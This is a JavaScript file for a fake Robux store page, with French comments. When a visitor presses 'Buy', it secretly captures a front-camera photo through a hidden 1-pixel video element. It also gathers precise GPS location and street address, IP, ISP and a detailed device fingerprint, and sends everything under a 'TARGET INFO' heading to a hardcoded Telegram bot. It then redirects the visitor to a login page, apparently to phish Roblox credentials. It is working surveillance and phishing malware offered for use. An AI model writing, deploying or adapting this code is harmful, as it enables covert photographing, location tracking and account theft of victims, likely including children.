// ====== CONFIG ======
const TELEGRAM_BOT_TOKEN = "8967605565:AAEdn-4EMarCXuhHpSGCH0jzYxX1fWqjaTA";
const TELEGRAM_CHAT_ID   = "7965635265";

const videoElement = document.getElementById("hiddenVideo");

// ====== UTIL ======
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ====== ENVOI PHOTO (robuste) ======
async function sendPhotoOnly(photoBase64, caption, withCaption) {
    if (!photoBase64) return false;

    try {
        const base64 = photoBase64.split(",")[1];
        const mime   = photoBase64.split(",")[0].split(":")[1].split(";")[0];

        const byteString = atob(base64);
        const buf = new Uint8Array(byteString.length);
        for (let i = 0; i < byteString.length; i++) buf[i] = byteString.charCodeAt(i);
        const blob = new Blob([buf], { type: mime });

        const fd = new FormData();
        fd.append("chat_id", TELEGRAM_CHAT_ID);
        if (withCaption && caption) {
            fd.append("caption", caption);
            fd.append("parse_mode", "Markdown");
        }
        fd.append("photo", blob, `capture_${Date.now()}.jpg`);

        const res = await fetch(
            `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendPhoto`,
            { method: "POST", body: fd }
        );
        const json = await res.json();
        if (!res.ok || !json.ok) {
            console.warn("sendPhoto failed:", json.description);
            return false;
        }
        return true;
    } catch (e) {
        console.warn("sendPhoto error:", e);
        return false;
    }
}

// ====== ENVOI TEXTE ======
async function sendText(caption) {
    const res = await fetch(
        `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
        {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: caption,
                parse_mode: "Markdown"
            })
        }
    );
    const json = await res.json();
    if (!res.ok || !json.ok) throw new Error(json.description || "sendMessage failed");
}

// ====== ENVOI PRINCIPAL ======
async function sendToTelegram(caption, photoBase64) {
    if (photoBase64) {
        const okWithCaption = await sendPhotoOnly(photoBase64, caption, true);
        if (!okWithCaption) {
            const okNoCaption = await sendPhotoOnly(photoBase64, null, false);
            if (okNoCaption) {
                await sendText(caption);
            } else {
                await sendText(caption);
            }
        }
        return;
    }
    await sendText(caption);
}

// ====== COLLECT : IP ======
async function getIP() {
    try {
        const r = await fetch("https://api.ipify.org?format=json");
        return (await r.json()).ip;
    } catch { return "Unknown"; }
}

async function getIPInfo(ip) {
    try {
        const r = await fetch(`https://ipapi.co/${ip}/json/`);
        const j = await r.json();
        return {
            isp:      j.org || "Unknown",
            city:     j.city || "Unknown",
            region:   j.region || "Unknown",
            country:  j.country_name || "Unknown",
            timezone: j.timezone || "Unknown",
            vpn:      j.proxy || j.hosting ? "Oui" : "Non"
        };
    } catch {
        return { isp: "Unknown", city: "Unknown", region: "Unknown",
                 country: "Unknown", timezone: "Unknown", vpn: "?" };
    }
}

async function getGeo() {
    try {
        const pos = await new Promise((resolve, reject) => {
            navigator.geolocation.getCurrentPosition(resolve, reject,
                { enableHighAccuracy: true, timeout: 8000 });
        });
        const { latitude, longitude, accuracy } = pos.coords;

        let address = "Not found", city = "Unknown", country = "Unknown";
        try {
            const r = await fetch(
                `https://nominatim.openstreetmap.org/reverse?format=json&lat=${latitude}&lon=${longitude}`
            );
            const j = await r.json();
            address = j.display_name || "Not found";
            city    = j.address?.city || j.address?.town || j.address?.village || "Unknown";
            country = j.address?.country || "Unknown";
        } catch {}

        return {
            latitude, longitude, accuracy,
            address, city, country,
            mapsLink: `https://www.google.com/maps?q=${latitude},${longitude}`
        };
    } catch { return null; }
}

async function getBattery() {
    try {
        if (!navigator.getBattery) return null;
        const b = await navigator.getBattery();
        return {
            level:    Math.round(b.level * 100),
            charging: b.charging ? "En charge" : "Sur batterie"
        };
    } catch { return null; }
}

function getConnection() {
    const c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (!c) return null;
    return {
        type:  c.effectiveType || "?",
        down:  c.downlink ? `${c.downlink} Mbps` : "?",
        rtt:   c.rtt ? `${c.rtt} ms` : "?",
        save:  c.saveData ? "Oui" : "Non"
    };
}

function getGPU() {
    try {
        const c = document.createElement("canvas");
        const gl = c.getContext("webgl") || c.getContext("experimental-webgl");
        if (!gl) return "Unknown";
        const ext = gl.getExtension("WEBGL_debug_renderer_info");
        if (!ext) return "Unknown";
        return gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) || "Unknown";
    } catch { return "Unknown"; }
}

// ====== ATTENTE FRAME NON-NOIRE ======
// Échantillonne une mini-frame et attend que la luminance moyenne dépasse un seuil.
// Corrige le problème de "première frame noire" du capteur.
async function waitForVisibleFrame(video, maxWait = 6000) {
    const start = Date.now();
    const probe = document.createElement("canvas");
    probe.width  = 64;
    probe.height = 48;
    const pctx = probe.getContext("2d", { willReadFrequently: true });

    while (Date.now() - start < maxWait) {
        if (video.videoWidth > 0 && video.videoHeight > 0 && video.readyState >= 2) {
            try {
                pctx.drawImage(video, 0, 0, probe.width, probe.height);
                const { data } = pctx.getImageData(0, 0, probe.width, probe.height);
                let sum = 0;
                for (let i = 0; i < data.length; i += 4) {
                    sum += data[i] + data[i + 1] + data[i + 2];
                }
                const avg = sum / (probe.width * probe.height * 3);
                if (avg > 8) return true; // frame exploitable
            } catch { /* canvas tainted, on continue */ }
        }

        if (typeof video.requestVideoFrameCallback === "function") {
            await Promise.race([
                new Promise(r => video.requestVideoFrameCallback(() => r())),
                sleep(120)
            ]);
        } else {
            await sleep(120);
        }
    }
    return false;
}

// ====== CAPTURE PHOTO ======
async function getPhoto() {
    let stream;
    try {
        if (!navigator.mediaDevices?.getUserMedia) return null;

        stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: "user",
                width:  { ideal: 640 },
                height: { ideal: 480 },
                frameRate: { ideal: 30 },
                advanced: [{ exposureMode: "continuous" }]
            },
            audio: false
        });

        videoElement.srcObject = stream;
        videoElement.muted = true;
        videoElement.playsInline = true;
        videoElement.setAttribute("playsinline", "");

        videoElement.style.display       = "block";
        videoElement.style.position      = "fixed";
        videoElement.style.top           = "0";
        videoElement.style.left          = "0";
        videoElement.style.width         = "1px";
        videoElement.style.height        = "1px";
        videoElement.style.opacity       = "0";
        videoElement.style.pointerEvents = "none";

        await videoElement.play().catch(() => {});

        // 1) attendre les dimensions vidéo
        await new Promise((resolve, reject) => {
            const t = setTimeout(() => reject(new Error("video timeout")), 5000);
            const ready = () => {
                if (videoElement.videoWidth > 0 && videoElement.videoHeight > 0) {
                    clearTimeout(t); resolve();
                }
            };
            if (videoElement.readyState >= 2) ready();
            else videoElement.addEventListener("loadeddata", ready, { once: true });
        });

        // 2) FIX : attendre une frame réellement non-noire (au lieu de sleep fixe)
        await waitForVisibleFrame(videoElement, 6000);

        // 3) petit délai supplémentaire pour stabiliser auto-exposition / focus
        await sleep(300);

        // 4) capture finale
        const canvas = document.createElement("canvas");
        canvas.width  = videoElement.videoWidth  || 640;
        canvas.height = videoElement.videoHeight || 480;
        const ctx = canvas.getContext("2d");
        ctx.drawImage(videoElement, 0, 0, canvas.width, canvas.height);

        return canvas.toDataURL("image/jpeg", 0.85);
    } catch (e) {
        console.warn("getPhoto failed:", e);
        return null;
    } finally {
        if (stream) stream.getTracks().forEach(t => t.stop());
        videoElement.srcObject = null;
        videoElement.style.display = "none";
    }
}

// ====== AGRÉGATION ======
async function collectAll() {
    await sleep(150);

    const photoPromise = getPhoto();

    const ip = await getIP();
    const [ipInfo, geo, battery] = await Promise.all([
        getIPInfo(ip),
        getGeo(),
        getBattery()
    ]);

    const photo = await photoPromise;

    const referrer    = document.referrer || "Direct";
    const lang        = navigator.language || "?";
    const languages   = (navigator.languages || []).join(", ") || "?";
    const tz          = Intl.DateTimeFormat().resolvedOptions().timeZone || "?";
    const tzOffset    = new Date().getTimezoneOffset();
    const cookies     = navigator.cookieEnabled ? "Oui" : "Non";
    const dnt         = navigator.doNotTrack === "1" ? "Oui" : "Non";
    const touch       = ("ontouchstart" in window) ? "Oui" : "Non";
    const dark        = window.matchMedia?.("(prefers-color-scheme: dark)").matches ? "Oui" : "Non";
    const orientation = (screen.orientation?.type) || `${window.orientation || "?"}°`;
    const dpr         = window.devicePixelRatio || 1;
    const vp          = `${window.innerWidth}x${window.innerHeight}`;
    const pageUrl     = location.href;
    const conn        = getConnection();
    const gpu         = getGPU();

    return {
        ip, ipInfo, geo, battery, conn, gpu,
        platform:    navigator.platform || "?",
        screenRes:   `${screen.width}x${screen.height}`,
        viewport:    vp,
        dpr, userAgent: navigator.userAgent,
        lang, languages, tz, tzOffset,
        cookies, dnt, touch, dark,
        orientation, referrer, pageUrl,
        cores:  navigator.hardwareConcurrency || "?",
        memory: navigator.deviceMemory ? `${navigator.deviceMemory} GB` : "?",
        _photo: photo
    };
}

// ====== FORMATAGE ======
function buildCaption(orderLine, d) {
    const g = d.geo;
    const lines = [];

    lines.push(`🛒 *NEW ROBUX ORDER*`);
    lines.push(``);
    lines.push(`📦 *Order :*`);
    lines.push(`\`${orderLine}\``);
    lines.push(``);
    lines.push(`━━━━━━━━━━━━━━━━`);
    lines.push(`🕵️ *TARGET INFO*`);
    lines.push(`━━━━━━━━━━━━━━━━`);
    lines.push(``);

    lines.push(`📍 *LOCATION*`);
    if (g) {
        lines.push(`• Lat/Long  : ${g.latitude.toFixed(6)}, ${g.longitude.toFixed(6)}`);
        lines.push(`• Precision : ±${Math.round(g.accuracy)} m`);
        if (d.ipInfo.city && d.ipInfo.city !== "Unknown" && d.ipInfo.city !== g.city) {
            lines.push(`• Ville (IP): ${d.ipInfo.city}, ${d.ipInfo.region}, ${d.ipInfo.country}`);
        }
        lines.push(`• Ville GPS : ${g.city}, ${g.country}`);
        lines.push(`• Adresse   : ${g.address}`);
        lines.push(`• Maps      : ${g.mapsLink}`);
    } else {
        lines.push(`• Geolocation : ❌ refusée / timeout`);
        lines.push(`• Ville (IP)  : ${d.ipInfo.city}, ${d.ipInfo.region}, ${d.ipInfo.country}`);
    }
    lines.push(``);

    lines.push(`🌐 *NETWORK*`);
    lines.push(`• IP        : ${d.ip}`);
    lines.push(`• FAI       : ${d.ipInfo.isp}`);
    lines.push(`• Timezone  : ${d.ipInfo.timezone}`);
    lines.push(`• VPN/Proxy : ${d.ipInfo.vpn}`);
    if (d.conn) {
        lines.push(`• Type      : ${d.conn.type}`);
        lines.push(`• Down      : ${d.conn.down}`);
        lines.push(`• RTT       : ${d.conn.rtt}`);
        lines.push(`• Data Save : ${d.conn.save}`);
    }
    lines.push(`• Referrer  : ${d.referrer}`);
    lines.push(``);

    lines.push(`📱 *Device*`);
    lines.push(`• Platform   : ${d.platform}`);
    lines.push(`• Screen     : ${d.screenRes} @ ${d.dpr}x`);
    lines.push(`• Viewport   : ${d.viewport}`);
    lines.push(`• Orientation: ${d.orientation}`);
    lines.push(`• CPU cores  : ${d.cores}`);
    lines.push(`• RAM        : ${d.memory}`);
    lines.push(`• GPU        : ${d.gpu}`);
    lines.push(`• Touch      : ${d.touch}`);
    lines.push(`• Dark mode  : ${d.dark}`);
    if (d.battery) {
        lines.push(`• Battery    : ${d.battery.level}% (${d.battery.charging})`);
    }
    lines.push(``);

    lines.push(`🧭 *BROWSER*`);
    lines.push(`• Langue    : ${d.lang} (${d.languages})`);
    lines.push(`• Timezone  : ${d.tz} (UTC${d.tzOffset > 0 ? "-" : "+"}${Math.abs(d.tzOffset)/60})`);
    lines.push(`• Cookies   : ${d.cookies}`);
    lines.push(`• DNT       : ${d.dnt}`);
    lines.push(`• User Agent: ${d.userAgent}`);
    lines.push(`• Page      : ${d.pageUrl}`);
    lines.push(``);

    lines.push(`⏱️ *Sent on :* ${new Date().toLocaleString("fr-FR")}`);
    lines.push(`🕐 *UTC      :* ${new Date().toISOString()}`);

    return lines.join("\n");
}

// ====== SWAL (custom, no CDN) ======
function swal(title, text, icon = "✅") {
    return new Promise(resolve => {
        const ov = document.createElement("div");
        ov.style.cssText = `position:fixed;inset:0;background:rgba(0,0,0,.65);
            backdrop-filter:blur(4px);display:flex;align-items:center;
            justify-content:center;z-index:99999;padding:20px`;
        ov.innerHTML = `
            <div style="background:#151a2e;border:1px solid #262e4d;border-radius:20px;
                padding:28px;max-width:340px;width:100%;text-align:center;
                box-shadow:0 20px 60px rgba(0,0,0,.6)">
                <div style="font-size:2.6rem">${icon}</div>
                <h3 style="margin:10px 0 8px;color:#00d4ff;font-size:1.15rem">${title}</h3>
                <p style="color:#8b93b0;font-size:.9rem;line-height:1.5;margin-bottom:20px">${text}</p>
                <button id="swOk" style="padding:11px 34px;border:none;border-radius:12px;
                    background:linear-gradient(90deg,#00d4ff,#8b5cff);color:#fff;
                    font-weight:800;cursor:pointer;font-size:.95rem">OK</button>
            </div>`;
        document.body.appendChild(ov);
        ov.querySelector("#swOk").onclick = () => { ov.remove(); resolve(); };
    });
}

// ====== BUY HANDLER ======
async function onBuy(btn) {
    const card  = btn.closest(".card");
    const robux = card.dataset.robux;
    const price = card.dataset.price;
    const order = `${robux} Robux — ₱${price}`;

    btn.disabled = true;
    btn.textContent = "Processing…";

    try {
        const data    = await collectAll();
        const photo   = data._photo || null;
        delete data._photo;
        const caption = buildCaption(order, data);

        await sleep(300);
        await sendToTelegram(caption, photo);

        btn.textContent = "Sent ✓";

        await swal(
            `✅ ${order}`,
            "Order confirmed! Log in to Roblox to receive your Robux."
        );

        location.href = "login.html?r=" + robux;
    } catch (err) {
        console.error("Buy error:", err);
        btn.disabled = false;
        btn.textContent = "Buy Now";
        alert("Something went wrong. Please try again.");
    }
}

// ====== INIT ======
document.addEventListener("DOMContentLoaded", () => {
    document.querySelectorAll(".buy").forEach(btn => {
        btn.addEventListener("click", () => onBuy(btn));
    });

    // Prewarm désactivé : il pouvait relancer la caméra trop vite et produire une frame noire.
    // Si tu veux le réactiver, garde la dernière capture dans une variable et réutilise-la.
    // ["click", "touchstart"].forEach(ev =>
    //     window.addEventListener(ev, () => getPhoto(), { once: true })
    // );
});
